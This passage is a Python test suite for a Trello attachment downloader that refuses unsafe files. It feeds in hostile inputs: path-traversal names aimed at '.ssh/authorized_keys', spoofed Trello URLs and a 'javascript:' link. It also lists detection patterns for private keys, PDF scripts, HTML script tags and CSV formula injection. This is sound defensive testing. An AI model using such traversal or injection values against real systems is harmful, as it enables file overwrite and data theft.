        self.assertEqual(caught.exception.which, which, args)
        return str(caught.exception)

    def test_hostile_names(self):
        for name in ("../../.ssh/authorized_keys.txt", "a/b.txt", "a\\b.txt", "..txt", "a..b.txt", "C:evil.txt", "notes.txt:hidden", ".profile.txt", ".txt", " lead.txt", "trail.txt ",
                     "trail.txt.", "inv\u202eisible.txt", "zero\x00.txt", "new\nline.txt", "tab\t.txt", "CON.txt", "nul.txt", "Com1.txt", "LPT9.pdf", "aux", "con.tar.txt", "a.NUL.txt", "x" * 252 + ".txt", "", "   ", None, 5):
            self.refused("the name", tool.check_name, name)

    def test_reasons_for_names(self):
        self.assertIn("a path in it", self.refused("the name", tool.check_name, "a/b.txt"))
        self.assertIn("`..`", self.refused("the name", tool.check_name, "a..b.txt"))
        self.assertIn("a colon", self.refused("the name", tool.check_name, "C:evil.txt"))
        self.assertIn("begins with a dot", self.refused("the name", tool.check_name, ".profile.txt"))
        self.assertIn("cannot be seen", self.refused("the name", tool.check_name, "inv\u202eisible.txt"))
        self.assertIn("space or ends with a dot", self.refused("the name", tool.check_name, "trail.txt."))
        self.assertIn("longer than", self.refused("the name", tool.check_name, "x" * 252 + ".txt"))
        self.assertIn("keeps for a device", self.refused("the name", tool.check_name, "CON.txt"))
        self.assertIn("no name", self.refused("the name", tool.check_name, ""))

    def test_names_that_pass(self):
        for name, extension in (("release-notes.txt", "txt"), ("Quarterly Report (final) v2!.PDF", "pdf"), ("a.b.c.Json", "json"), ("x" * 251 + ".txt", "txt"), ("console.txt", "txt"), ("\u00e9moji \u2603.png", "png"), ("invoice.pdf.exe", "exe")):
            self.assertEqual(tool.check_name(name), extension)

    def test_names_whose_type_cannot_be_told(self):
        self.assertIn("no extension", self.refused("the type", tool.check_name, "README"))
        self.assertIn("not plain letters and digits", self.refused("the type", tool.check_name, "a.t-x-t"))
        self.refused("the type", tool.check_name, "a.thisextensionislong")
        self.refused("the type", tool.check_name, "a.tx t")

    def test_types(self):
        for extension, stated in (("txt", "text/plain"), ("md", "text/markdown"), ("md", "text/plain"), ("csv", "text/csv"), ("csv", "text/plain"), ("json", "application/json"), ("png", "image/png"),
                                  ("jpg", "image/jpeg"), ("jpeg", "image/jpeg"), ("pdf", "application/pdf"), ("txt", "Text/Plain; charset=utf-8"), ("txt", " text/plain ")):
            self.assertEqual(tool.check_type(extension, stated), extension)
        for extension, stated in (("txt", "application/pdf"), ("pdf", "text/plain"), ("png", "image/jpeg"), ("jpg", "image/png"), ("json", "text/plain"), ("txt", ""), ("txt", None), ("txt", 5),
                                  ("txt", "text/plainx"), ("csv", "application/vnd.ms-excel")):
            self.assertIn("does not go with", self.refused("the type", tool.check_type, extension, stated))
        for extension in ("exe", "zip", "docx", "xlsx", "html", "htm", "svg", "js", "sh", "py", "bat", "log", "gif", "doc", "xlsm", "jar", "app", "dmg", ""):
            self.assertIn("not on the allowed list", self.refused("the type", tool.check_type, extension, "text/plain"))
        self.assertEqual(sorted(tool.ALLOWED), ["csv", "jpeg", "jpg", "json", "md", "pdf", "png", "txt"])

    def test_sizes(self):
        self.assertEqual(tool.SIZE_LIMIT, 5 * 1024 * 1024)
        for fine in (0, 1, tool.SIZE_LIMIT):
            tool.check_size(fine)
        self.assertIn("the limit is 5.0 MB", self.refused("the size", tool.check_size, tool.SIZE_LIMIT + 1))
        for bad in (None, True, -1, 12.5, "200", [200]):
            self.assertIn("does not state a size", self.refused("the size", tool.check_size, bad))

    def test_kind(self):
        good = {"isUpload": True, "url": "https://trello.com/1/cards/x/attachments/y/download/z"}
        tool.check_kind(good)
        tool.check_kind(dict(good, url="https://api.trello.com/1/cards/x"))
        self.assertIn("it is a link", self.refused("the kind", tool.check_kind, dict(good, isUpload=False)))
        for unsaid in (None, "true", 1, 0):
            self.assertIn("does not say whether", self.refused("the kind", tool.check_kind, dict(good, isUpload=unsaid)))
        for url in ("https://downloads.elsewhere.example/x", "https://trello.com.evil.example/x", None, "", "javascript:x", "https://sub.trello.com/x", "https://trello.com@evil.example/x"):
            self.assertIn("its address is not Trello's", self.refused("the kind", tool.check_kind, dict(good, url=url)))

    def test_claims_judge_the_files_own_name_and_check_both(self):
        base = {"isUpload": True, "url": "https://trello.com/1/x", "mimeType": "text/plain", "bytes": 10}
        self.assertEqual(tool.check_claims(dict(base, name="a.txt", fileName="a.txt")), "txt")
        self.assertEqual(tool.check_claims(dict(base, name="a.txt")), "txt")
        self.assertEqual(tool.check_claims(dict(base, name="Shown name", fileName="real.txt")), "txt")
        self.assertIn("the file's own name", self.refused("the type", tool.check_claims, dict(base, name="notes.txt", fileName="setup.exe")))
        self.assertIn("the file's own name", self.refused("the name", tool.check_claims, dict(base, name="notes.txt", fileName="../x.txt")))
        self.refused("the name", tool.check_claims, dict(base, name="../x.txt", fileName="fine.txt"))
        self.refused("the name", tool.check_claims, dict(base, name=".hidden", fileName="fine.txt"))
        tool.check_hostile("Shown name with no extension")
        self.refused("the name", tool.check_hostile, "a/b")
        self.refused("the size", tool.check_claims, dict(base, name="a.txt", bytes=None))
        self.refused("the kind", tool.check_claims, dict(base, name="a.txt", isUpload=False))
        self.assertEqual(tool.own_name({"name": "shown", "fileName": "own.txt"}), "own.txt")
        self.assertEqual(tool.own_name({"name": "shown.txt", "fileName": ""}), "shown.txt")
        self.assertEqual(tool.own_name({"name": "shown.txt", "fileName": 5}), "shown.txt")

    def test_bytes(self):
        tool.check_bytes("png", fake.PNG)
        tool.check_bytes("pdf", fake.PDF)
        tool.check_bytes("jpg", b"\xff\xd8\xff\xe0rest")
        tool.check_bytes("jpeg", b"\xff\xd8\xff\xe0rest")
        tool.check_bytes("txt", "plain text \u2603\n".encode("utf-8"))
        tool.check_bytes("md", b"# title\n")
        tool.check_bytes("csv", b"a,b\n1,2\n")
        tool.check_bytes("json", b'{"a": [1, 2]}')
        tool.check_bytes("txt", b"")
        self.assertIn("begins the way a PNG picture begins", self.refused("what the bytes are", tool.check_bytes, "jpg", fake.PNG))
        self.assertIn("does not begin the way a .png file begins", self.refused("what the bytes are", tool.check_bytes, "png", b"plain"))
        self.refused("what the bytes are", tool.check_bytes, "pdf", b" %PDF-1.4")
        self.assertIn("a zero byte", self.refused("what the bytes are", tool.check_bytes, "txt", b"abc\x00def"))
        self.assertIn("not readable as text", self.refused("what the bytes are", tool.check_bytes, "txt", b"\xff\xfe\xfd"))
        self.assertIn("is not JSON", self.refused("what the bytes are", tool.check_bytes, "json", b"not json {"))
        for start in (b"PK\x03\x04", b"MZ", b"\x7fELF", b"%PDF-", b"GIF8", b"Rar!", b"BZh"):
            for extension in ("txt", "md", "csv", "json"):
                self.assertIn("begins the way", self.refused("what the bytes are", tool.check_bytes, extension, start + b" and more"))
        self.assertEqual(len(tool.OTHER_KINDS), 14)
        self.refused("what the bytes are", tool.check_bytes, "jpg", b"\xff\xd8\x00rest")
        self.refused("what the bytes are", tool.check_bytes, "png", b"\x89PNG and not the rest")
        self.assertIn("begins the way an archive", self.refused("what the bytes are", tool.check_bytes, "txt", b"PK\x03\x04 made up"))
        self.assertIn("begins the way a PDF begins", self.refused("what the bytes are", tool.check_bytes, "txt", b"%PDF-1.4 made up"))

    def test_scan(self):
        tool.scan("txt", b"harmless text\n")
        tool.scan("pdf", fake.PDF)
        tool.scan("png", fake.PNG)
        tool.scan("csv", b"a,b\n-5,+3.2\n1,10%\n")
        tool.scan("json", b'{"a": 1}')
        self.assertIn("test string", self.refused("the scan", tool.scan, "txt", b"x" + tool.TEST_STRING_HALVES[0] + tool.TEST_STRING_HALVES[1]))
        self.assertIn("a program inside", self.refused("the scan", tool.scan, "png", fake.PNG + b"MZ..This program cannot be run in DOS mode"))
        self.assertIn("a program inside", self.refused("the scan", tool.scan, "pdf", fake.PDF + b"\x7fELF"))
        self.assertIn("an archive inside", self.refused("the scan", tool.scan, "png", fake.PNG + b"PK\x03\x04"))
        self.assertIn("a private key", self.refused("the scan", tool.scan, "txt", b"-----BEGIN " + b"RSA PRIVATE KEY-----"))
        self.assertIn("a private key", self.refused("the scan", tool.scan, "txt", b"-----BEGIN " + b"PRIVATE KEY-----"))
        self.assertIn("a private key", self.refused("the scan", tool.scan, "txt", b"PuTTY-User-" + b"Key-File-2"))
        self.assertIn("a private key", self.refused("the scan", tool.scan, "txt", b"-----BEGIN PGP " + b"PRIVATE KEY BLOCK-----"))
        for mark in (b"/JavaScript", b"/JS", b"/OpenAction", b"/AA", b"/Launch", b"/EmbeddedFile", b"/SubmitForm", b"/GoToR", b"/RichMedia", b"/XFA", b"/J#61vaScript", b"/Open#41ction"):
            self.assertIn("the PDF has", self.refused("the scan", tool.scan, "pdf", fake.PDF.replace(b"/Type /Catalog", b"/Type /Catalog " + mark + b" 1")))
        tool.scan("pdf", fake.PDF.replace(b"/Type /Catalog", b"/Type /Catalog /JSON /AAA"))
        self.assertIn("starts a script", self.refused("the scan", tool.scan, "txt", b"\n #!/bin/sh\n".lstrip(b" ").replace(b"\n #", b"\n#")))
        self.assertIn("starts a script", self.refused("the scan", tool.scan, "md", b"\xef\xbb\xbf#!/bin/sh\n"))
        self.assertIn("a script tag", self.refused("the scan", tool.scan, "md", b"hello < ScRiPt >x"))
        self.assertIn("a frame", self.refused("the scan", tool.scan, "txt", b"<iframe src=x>"))
        self.assertIn("a frame", self.refused("the scan", tool.scan, "json", b'{"a": "JavaScript :x"}'))
        for lead in ("=", "+", "-", "@", "\uff1d", "\uff0b", "\uff0d", "\uff20"):
            for row in ("a,%scmd" % lead, 'a;"%sSUM(1)"' % lead, "a\t %sx" % lead, "%sx,b" % lead):
                self.assertIn("a formula", self.refused("the scan", tool.scan, "csv", row.encode("utf-8")))
        tool.scan("txt", b"=SUM(1) is fine in text")

    def test_saved_names(self):
        ident = A(4)
        for name, extension, want in (("Quarterly Report (final) v2!.PDF", "pdf", "quarterly-report-final-v2.pdf"), ("release-notes.txt", "txt", "release-notes.txt"), ("photo.JPEG", "jpeg", "photo.jpg"),
                                      ("!!!.txt", "txt", "attachment.txt"), ("a.b.c.json", "json", "a-b-c.json"), ("\u00e9\u2603.png", "png", "attachment.png"), ("x" * 80 + ".txt", "txt", "x" * 40 + ".txt"),
                                      ("a" * 39 + "-b.txt", "txt", "a" * 39 + ".txt"), ("--a--b--.md", "md", "a-b.md")):
            got = tool.saved_name(ident, name, extension)
            self.assertEqual(got, ident + "-" + want)
            self.assertRegex(got, r"\A[0-9a-f]{24}-[a-z0-9]+(-[a-z0-9]+)*\.[a-z]+\Z")


# ------------------------------------------------------------------ an explicit download


class Download(Base):
    def setUp(self):
        Base.setUp(self)
        code, out = self.sync()
        self.assertEqual(code, 0, out)
        self.after_sync = len(self.received())

    def asked_for_contents(self):
        return [r["path"].split("/")[4] for r in self.received() if r["path"].endswith("/download")]

    def test_one_honest_file_is_saved(self):
        code, out = self.download(1)
        self.assertEqual(code, 0, out)
        want = fake.content_of(A(1))
        name = A(1) + "-release-notes.txt"
        self.assertEqual(files_in(self.dl), [name, tool.LOG_NAME])
        with open(os.path.join(self.dl, name), "rb") as f:
            self.assertEqual(f.read(), want)
        self.assertEqual(os.stat(os.path.join(self.dl, name)).st_mode & 0o777, 0o600)
        self.assertEqual(os.stat(os.path.join(self.dl, tool.LOG_NAME)).st_mode & 0o777, 0o600)
        self.assertIn("RESULT: SAVED. One file, after seven checks, and its line is in the log.", out)
        self.assertEqual(out.count("passed:"), 7)
        for n in range(7):
            self.assertIn("\n%d. " % n, out)
        self.assertIn("SAVED as %s" % name, out)
        self.assertIn("57 bytes. SHA-256 %s." % hashlib.sha256(want).hexdigest(), out)
        self.assertIn("THIS TOOL DID NOT OPEN OR RUN IT", out)
        self.assertIn("%-70s %10d bytes   NEW" % (name, 57), out)
        self.assertIn("no repository was found in it or in any folder above it", out)
        self.assertEqual(self.asked_for_contents(), [A(1)])

    def test_the_log_line(self):
        self.download(1)
        entries = self.log()
        self.assertEqual(len(entries), 1)
        want = fake.content_of(A(1))
        self.assertEqual({k: v for k, v in entries[0].items() if k != "time"},
                         {"card": fake.SHORT, "attachment": A(1), "outcome": "saved", "check": None, "reason": None, "saved_as": A(1) + "-release-notes.txt", "bytes": 57,
                          "sha256": hashlib.sha256(want).hexdigest(), "stated_type": "text/plain", "stated_size": 57})
        self.assertRegex(entries[0]["time"], r"\A20[0-9]{2}-[01][0-9]-[0-3][0-9]T[0-2][0-9]:[0-5][0-9]:[0-5][0-9]Z\Z")

    def test_the_time_in_the_log_is_the_clock(self):
        with mock.patch.object(tool, "now_utc", lambda: "2031-02-03T04:05:06Z"):
            self.download(1)
        self.assertEqual(self.log()[0]["time"], "2031-02-03T04:05:06Z")
        self.assertRegex(tool.now_utc(), r"\A20[0-9]{2}-[0-9]{2}-[0-9]{2}T[0-9:]{8}Z\Z")

    def test_each_honest_type(self):
        for n, name in ((2, "export.csv"), (3, "diagram.png"), (4, "quarterly-report-final-v2.pdf")):
            code, out = self.download(n)
            self.assertEqual(code, 0, out)
            with open(os.path.join(self.dl, "%s-%s" % (A(n), name)), "rb") as f:
                self.assertEqual(f.read(), fake.content_of(A(n)))
        self.assertEqual(self.saved(), sorted("%s-%s" % (A(n), name) for n, name in ((2, "export.csv"), (3, "diagram.png"), (4, "quarterly-report-final-v2.pdf"))))
        self.assertEqual([e["outcome"] for e in self.log()], ["saved"] * 3)
        self.assertIn("Only its beginning was looked at", out)

    def test_requests_of_one_download(self):
        code, out = self.download(1)
        self.assertEqual(self.received()[self.after_sync:], [{"host": fake.API_HOST, "method": "GET", "path": "/cards/%s" % fake.CARD},
                                                              {"host": fake.API_HOST, "method": "GET", "path": "/cards/%s/attachments/%s" % (fake.CARD, A(1))},
                                                              {"host": fake.API_HOST, "method": "GET", "path": "/cards/%s/attachments/%s/download" % (fake.CARD, A(1))}])
        self.assertIn("Requests sent: 3, all to api.trello.test (the made-up Trello). Every one was a GET", out)
        self.assertIn("/cards/{card}/attachments/{id}/download  x1", out)

    def test_refused_by_what_trello_states_and_never_fetched(self):
        wants = {5: ("the type", "not on the allowed list"), 6: ("the size", "Trello states a size of 9.0 MB, and the limit is 5.0 MB"), 7: ("the name", "a path in it"),
                 8: ("the name", "a path in it"), 9: ("the name", "begins with a dot"), 13: ("the type", "not on the allowed list"), 14: ("the type", "the file's own name"),
                 15: ("the type", "not on the allowed list"), 16: ("the size", "does not state a size"), 17: ("the type", "not on the allowed list"),
                 18: ("the kind", "its address is not Trello's")}
        for n, (check, words) in wants.items():
            code, out = self.download(n)
            self.assertEqual(code, 2, (n, out))
            self.assertIn("REFUSED by %s: " % check, out)
            self.assertIn(words, out)
            self.assertIn("RESULT: NOT SAVED.", out)
            self.assertIn("Nothing was saved. The checks after this one were not made.", out)
            self.assertNotIn("SAVED as", out)
            entry = self.log()[-1]
            self.assertEqual((entry["attachment"], entry["outcome"], entry["check"], entry["saved_as"], entry["sha256"], entry["bytes"]), (A(n), "refused", check, None, None, None))
            self.assertIn(words, entry["reason"])
        self.assertEqual(self.saved(), [])
        self.assertEqual(self.asked_for_contents(), [])
        self.assertEqual(len(self.log()), len(wants))
        self.assertEqual(files_in(self.temp)[:1], ["DOWNLOADS/" + tool.LOG_NAME])

    def test_refused_by_what_is_inside_the_file(self):
        wants = {10: ("what the bytes are", "begins the way an archive"), 11: ("the size", "more arrived than the 200 bytes Trello stated"), 12: ("the scan", "the PDF has")}
        for n, (check, words) in wants.items():
            code, out = self.download(n)
            self.assertEqual(code, 2, (n, out))
            self.assertIn("REFUSED by %s: " % check, out)
            self.assertIn(words, out)
            self.assertEqual((self.log()[-1]["check"], self.log()[-1]["outcome"]), (check, "refused"))
        self.assertEqual(self.saved(), [])
        self.assertEqual(self.asked_for_contents(), [A(10), A(11), A(12)])

    def test_nothing_is_left_behind_by_a_refusal(self):
        for n in (7, 8, 10, 11, 12):
            self.download(n)
        self.assertEqual(files_in(self.dl), [tool.LOG_NAME])
        self.assertEqual(sorted(os.listdir(self.tr)), ["fake-trello.json", "received.json"])
        self.assertEqual(sorted(os.listdir(self.temp)), ["DOWNLOADS", "OUT", "TRELLO", "allow.json", "inside.json"])
        self.assertEqual(files_in(self.out), ["attachments.json", "attachments.md"])

    def test_a_link_is_never_downloaded_and_trello_is_not_even_asked(self):
        for n in LINKS:
            code, out = self.download(n)
            self.assertEqual(code, 2, out)
            self.assertIn("REFUSED by the kind: the index says it is a link. A link is never downloaded", out)
            self.assertIn("Requests sent: 0", out)
        code, out = self.download(30)
        self.assertEqual(code, 2)
        self.assertIn("does not say whether it is an uploaded file or a link", out)
        self.assertEqual(len(self.received()), self.after_sync)
        self.assertEqual({r["host"] for r in self.received()}, {fake.API_HOST})
        self.assertEqual(self.saved(), [])
        self.assertEqual([e["check"] for e in self.log()], ["the kind"] * 11)

    def test_an_index_edited_to_call_a_link_an_upload(self):
        index = self.index()
        for a in index["attachments"]:
            if a["id"] == A(21):
                a["kind"] = "uploaded file"
        put(self.index_path, index)
        code, out = self.download(21)
        self.assertEqual(code, 2, out)
        self.assertIn("REFUSED by the kind: it is a link.", out)
        self.assertEqual(self.asked_for_contents(), [])
        self.assertEqual({r["host"] for r in self.received()}, {fake.API_HOST})
        self.assertEqual(self.saved(), [])

    def test_there_is_no_way_to_ask_for_more_than_one(self):
        for ident in ("all", "*", A(1) + "," + A(2), A(1) + " " + A(2), A(1)[:-1], "", A(1).upper(), "../x"):
            code, out = self.download(ident)
            self.assertEqual(code, 1, (ident, out))
            self.assertIn("--id is ONE attachment's identifier", out)
            self.assertEqual(self.log()[-1]["outcome"], "refused")
            self.assertEqual(self.log()[-1]["check"], "before the checks")
        self.assertEqual(len(self.received()), self.after_sync)
        self.assertEqual(self.saved(), [])
        code, out = self.run_tool("download", "--source", "fake", "--index", self.index_path, "--allowlist", self.allow, "--downloads", self.dl, "--state", self.tr)
        self.assertEqual(code, 2)
        self.assertIn("--id", out)
        code, out = self.run_tool("download", "--source", "fake", "--index", self.index_path, "--id", A(5), "--id", A(2), "--allowlist", self.allow, "--downloads", self.dl, "--state", self.tr)
        self.assertEqual(code, 2)
        self.assertIn("--id was given more than once. A download names ONE attachment", out)
        self.assertEqual(self.saved(), [])
        self.assertEqual(len(self.received()), self.after_sync)

    def test_an_identifier_that_is_not_in_the_index(self):
        code, out = self.download(99)
        self.assertEqual(code, 1)
        self.assertIn("the local index has no attachment with that identifier", out)
        self.assertEqual(len(self.received()), self.after_sync)
        self.assertEqual(self.log()[-1]["attachment"], A(99))

    def test_an_attachment_on_the_card_but_not_in_the_index(self):
        index = self.index()
        index["attachments"] = [a for a in index["attachments"] if a["id"] != A(1)]
        put(self.index_path, index)
        code, out = self.download(1)
        self.assertEqual(code, 1)
        self.assertIn("sync first", out)
        self.assertEqual(self.saved(), [])
        self.assertEqual(len(self.received()), self.after_sync)

    def test_an_attachment_taken_off_the_card_since(self):
        self.edit(lambda s: s["attachments"].pop(0))
        code, out = self.download(1)
        self.assertEqual(code, 1)
        self.assertIn("did not describe that attachment (status 404)", out)
        self.assertEqual(self.asked_for_contents(), [])

    def test_what_trello_says_now_must_be_what_the_index_says(self):
        for change in ({"name": "other.txt", "fileName": "other.txt"}, {"bytes": 58}, {"mimeType": "text/markdown"}, {"date": "2026-11-29T09:15:00.000Z"}, {"fileName": "renamed.txt"}):
            self.edit(lambda s, change=change: self.row(s, 2).update(change))
            code, out = self.download(2)
            self.assertEqual(code, 2, (change, out))
            self.assertIn("REFUSED by the kind: what Trello says about it now is not what the index says. Sync again", out)
            self.edit(lambda s: s.update(attachments=fake.default_state()["attachments"]))
        self.assertEqual(self.asked_for_contents(), [])
        self.assertEqual(self.saved(), [])

    def test_an_upload_that_became_a_link(self):
        self.edit(lambda s: self.row(s, 1).update(isUpload=False, url="https://drive.example.test/x"))
        code, out = self.download(1)
        self.assertEqual(code, 2)
        self.assertIn("REFUSED by the kind: it is a link", out)
        self.assertEqual(self.asked_for_contents(), [])
        self.assertEqual({r["host"] for r in self.received()}, {fake.API_HOST})

    def test_a_hostile_name_shown_on_the_card_is_refused_though_the_files_own_name_is_fine(self):
        self.edit(lambda s: self.row(s, 1).update(name="../../evil"))
        self.sync()
        code, out = self.download(1)
        self.assertEqual(code, 2, out)
        self.assertIn("REFUSED by the name: the name has a path in it", out)
        self.assertIn("The file's own name is not the name shown on the card.", out)
        self.assertEqual(self.asked_for_contents(), [])
        self.assertEqual(self.saved(), [])

    def test_a_name_shown_on_the_card_with_no_extension_is_fine_when_the_files_own_name_has_one(self):
        self.edit(lambda s: self.row(s, 1).update(name="Release notes for the team"))
        self.sync()
        code, out = self.download(1)
        self.assertEqual(code, 0, out)
        self.assertEqual(self.saved(), [A(1) + "-release-notes.txt"])

    def test_fewer_bytes_than_stated(self):
        self.edit(lambda s: self.row(s, 1).update(bytes=500))
        self.sync()
        code, out = self.download(1)
        self.assertEqual(code, 2)
        self.assertIn("REFUSED by the size: 57 bytes arrived and Trello stated 500", out)
        self.assertEqual(self.saved(), [])

    def test_one_byte_more_than_stated(self):
        self.edit(lambda s: self.row(s, 1).update(bytes=56))
        self.sync()
        code, out = self.download(1)
        self.assertEqual(code, 2)
        self.assertIn("more arrived than the 56 bytes Trello stated", out)
        self.assertEqual(self.saved(), [])

    def test_a_file_already_there_is_not_written_over(self):
        self.download(1)
        path = os.path.join(self.dl, A(1) + "-release-notes.txt")
        os.chmod(path, 0o600)
        with open(path, "wb") as f:
            f.write(b"what was there")
        code, out = self.download(1)
        self.assertEqual(code, 2)
        self.assertIn("REFUSED by the place: a file is already saved under that name", out)
        with open(path, "rb") as f:
            self.assertEqual(f.read(), b"what was there")
        self.assertEqual(self.asked_for_contents(), [A(1)])
        self.assertEqual([e["outcome"] for e in self.log()], ["saved", "refused"])

    def test_a_file_that_appears_while_fetching_is_not_written_over(self):
        path = os.path.join(self.dl, A(1) + "-release-notes.txt")
        real = tool.scan

        def appear(extension, data):
            put(path, "appeared")
            return real(extension, data)
        with mock.patch.object(tool, "scan", appear):
            code, out = self.download(1)
        self.assertEqual(code, 2)
        self.assertIn("a file appeared under that name", out)
        with open(path, encoding="utf-8") as f:
            self.assertEqual(f.read(), "appeared")
        self.assertEqual(files_in(self.dl), [A(1) + "-release-notes.txt", tool.LOG_NAME])

    def test_no_saved_file_is_marked_as_a_program_and_no_temporary_file_stays(self):
        for n in (1, 2, 3, 4):
            self.download(n)
        for name in files_in(self.dl):
            self.assertEqual(os.stat(os.path.join(self.dl, name)).st_mode & 0o177, 0, name)
            self.assertFalse(name.startswith(".attachments-"))
        self.assertEqual(len(files_in(self.dl)), 5)

    def test_the_log_does_not_hold_hostile_names(self):
        for n in (7, 8, 9, 14):
            self.download(n)
        with open(os.path.join(self.dl, tool.LOG_NAME), encoding="utf-8") as f:
            raw = f.read()
        for words in ("authorized_keys", "planted", ".profile", "setup.exe", "meeting-notes", ".ssh"):
            self.assertNotIn(words, raw)
        self.assertEqual(raw.count("\n"), 4)

    def test_every_attempt_adds_one_line_in_order(self):
        for n in (1, 5, 21, 10):
            self.download(n)
        self.download("all")
        self.assertEqual([(e["attachment"], e["outcome"]) for e in self.log()], [(A(1), "saved"), (A(5), "refused"), (A(21), "refused"), (A(10), "refused"), ("all", "refused")])
        for e in self.log():
            self.assertEqual(sorted(e), ["attachment", "bytes", "card", "check", "outcome", "reason", "saved_as", "sha256", "stated_size", "stated_type", "time"])
            self.assertEqual(e["card"], fake.SHORT)

    def test_the_output_shows_the_line_that_was_added(self):
        code, out = self.download(5)
        with open(os.path.join(self.dl, tool.LOG_NAME), encoding="utf-8") as f:
            line = f.read().strip()
        self.assertIn("THE LOG. One line was added to download-log.jsonl in the downloads folder:\n  " + line, out)
        self.assertIn("FILES IN THE DOWNLOADS FOLDER. Before: 1. After: 1.", out)


class DownloadBeforeTheChecks(Base):
    def setUp(self):
        Base.setUp(self)
        self.sync()
        self.after_sync = len(self.received())

    def refused(self, words, n=1, **kw):
        code, out = self.download(n, **kw)
        self.assertEqual(code, 1, out)
        self.assertIn(words, out)
        self.assertEqual(len(self.received()), self.after_sync)
        self.assertIn("Requests sent to Trello before this refusal: 0.", out)
        return out

    def git(self, repo, ignore):
        os.makedirs(os.path.join(repo, "dl"))
        subprocess.run(["git", "init", "-q", repo], check=True, capture_output=True)
        put(os.path.join(repo, ".gitignore"), ignore)
        return os.path.join(repo, "dl")

    def test_a_download_from_a_real_trello(self):
        code, out = self.run_tool("download", "--source", "live", "--index", self.index_path, "--id", A(1), "--allowlist", self.allow, "--downloads", self.dl)
        self.assertEqual(code, 1)
        self.assertIn("a download from a real Trello is not something this tool does", out)
        self.assertIn("Nothing was asked of Trello", out)
        self.assertEqual(files_in(self.dl), [])

    def test_an_index_made_from_a_real_trello(self):
        index = self.index()
        index["source"] = "live"
        put(self.index_path, index)
        self.refused("that index was made from a real Trello")
        self.assertEqual(files_in(self.dl), [])

    def test_no_index_or_not_ours(self):
        os.unlink(self.index_path)
        self.refused("--index is not there")
        put(self.index_path, "{}")
        self.refused("is not one this tool wrote")
        self.assertEqual(files_in(self.dl), [])

    def test_a_downloads_folder_that_is_not_there(self):
        self.refused("--downloads is not a folder that exists", downloads=os.path.join(self.temp, "nowhere"))

    def test_a_folder_inside_a_repository_that_git_does_not_ignore(self):
        dl = self.git(os.path.join(self.temp, "REPO"), "other/\n")
        self.refused("Git does not ignore that folder as a folder", downloads=dl)
        self.assertEqual(os.listdir(dl), [])

    def test_a_folder_whose_contents_are_ignored_with_some_taken_back(self):
        dl = self.git(os.path.join(self.temp, "REPO"), "dl/*\n!dl/*.txt\n")
        self.refused("Git does not ignore that folder as a folder", downloads=dl)
        self.assertEqual(os.listdir(dl), [])

    def test_a_folder_git_ignores_whole_is_accepted(self):
        dl = self.git(os.path.join(self.temp, "REPO"), "/dl/\n")
        code, out = self.download(1, downloads=dl)
        self.assertEqual(code, 0, out)
        self.assertIn("it is inside a Git repository, and Git says it ignores that folder whole", out)
        status = subprocess.run(["git", "-C", os.path.join(self.temp, "REPO"), "status", "--porcelain", "--untracked-files=all"], capture_output=True, text=True).stdout
        self.assertNotIn("dl/", status)

    def test_the_top_of_a_repository(self):
        self.git(os.path.join(self.temp, "REPO"), "")
        self.refused("--downloads is the top of a Git repository", downloads=os.path.join(self.temp, "REPO"))

    def test_another_kind_of_repository(self):
        self.assertEqual(tool.OTHER_REPOSITORIES, (".hg", ".svn", ".jj", ".bzr", ".fslckout", "_FOSSIL_", "CVS"))
        for mark in (".hg", ".svn", ".jj", ".bzr", ".fslckout", "_FOSSIL_", "CVS"):
            os.makedirs(os.path.join(self.temp, mark))
            self.refused("a repository of a kind this tool cannot ask (%s" % mark)
            os.rmdir(os.path.join(self.temp, mark))

    def test_git_that_cannot_be_asked(self):
        dl = self.git(os.path.join(self.temp, "REPO"), "/dl/\n")
        with mock.patch.object(tool.subprocess, "run", side_effect=OSError("no git")):
            self.refused("Git could not be asked", downloads=dl)

    def test_gits_environment_is_set_aside(self):
        dl = self.git(os.path.join(self.temp, "REPO"), "other/\n")
        excludes = os.path.join(self.temp, "excludes")
        put(excludes, "dl/\n")
        leaked = dict(zip(("GIT_CONFIG_COUNT", "GIT_CONFIG_" + "KEY_0", "GIT_CONFIG_VALUE_0"), ("1", "core.excludesFile", excludes)))
        with mock.patch.dict(os.environ, leaked):
            said = subprocess.run(["git", "-C", os.path.join(self.temp, "REPO"), "check-ignore", "-q", "--", dl], capture_output=True).returncode
            self.assertEqual(said, 0)           # with those settings Git WOULD say the folder is ignored
            self.refused("Git does not ignore that folder as a folder", downloads=dl)

    def test_this_repository_refuses_a_folder_that_is_handed_in(self):
        participant = os.path.abspath(os.path.join(SKILL, "..", ".."))
        in_git = subprocess.run(["git", "-C", participant, "rev-parse", "--is-inside-work-tree"], capture_output=True, text=True)
        if not os.path.isdir(os.path.join(participant, "context", "trello", "attachments")) or in_git.returncode != 0 or in_git.stdout.strip() != "true":
            self.skipTest("this copy of the skill is not in the repository")
        before = files_in(os.path.join(participant, "context", "trello", "attachments"))
        self.refused("Git does not ignore that folder as a folder", downloads=os.path.join(participant, "context", "trello", "attachments"))
        self.assertEqual(before, files_in(os.path.join(participant, "context", "trello", "attachments")))

    def test_a_log_that_is_a_link(self):
        victim = os.path.join(self.temp, "victim.txt")
        put(victim, "mine")
        os.symlink(victim, os.path.join(self.dl, tool.LOG_NAME))
        self.refused("the download log in that folder is a link")
        with open(victim, encoding="utf-8") as f:
            self.assertEqual(f.read(), "mine")

    def test_a_log_that_cannot_be_opened(self):
        os.makedirs(os.path.join(self.dl, tool.LOG_NAME))
        self.refused("is not a plain file of this tool's")
        os.rmdir(os.path.join(self.dl, tool.LOG_NAME))
        with mock.patch.object(tool.os, "open", side_effect=OSError("no")):
            self.refused("could not be opened for adding to. Nothing was asked of Trello")

    def test_fake_needs_state(self):
        code, out = self.run_tool("download", "--source", "fake", "--index", self.index_path, "--id", A(1), "--allowlist", self.allow, "--downloads", self.dl)
        self.assertEqual(code, 1)
        self.assertIn("--source fake needs --state", out)


class DownloadWhenThingsGoWrong(Base):
    """These give the tool a connection whose file contents the test controls."""

    def setUp(self):
        Base.setUp(self)
        self.sync()

    def go(self, content, n=1):
        net = fake.FakeNet.open(self.tr)
        conn = tool.Connection(lambda path, params=None: net.request(fake.API_HOST, "GET", path, params), "stand-in", content)
        del tool.LINES[:]
        args = argparse.Namespace(index=self.index_path, id=A(n), downloads=self.dl, allowlist=self.allow)
        code = tool.cmd_download(args, conn)
        return code, "\n".join(tool.LINES)

    def test_pieces_that_are_not_bytes(self):
        code, out = self.go(lambda card, ident: (200, iter(["text"])))
        self.assertEqual(code, 2)
        self.assertIn("did not arrive as a file does", out)
        self.assertEqual(self.saved(), [])

    def test_too_many_pieces(self):
        with mock.patch.object(tool, "MAX_PIECES", 3):
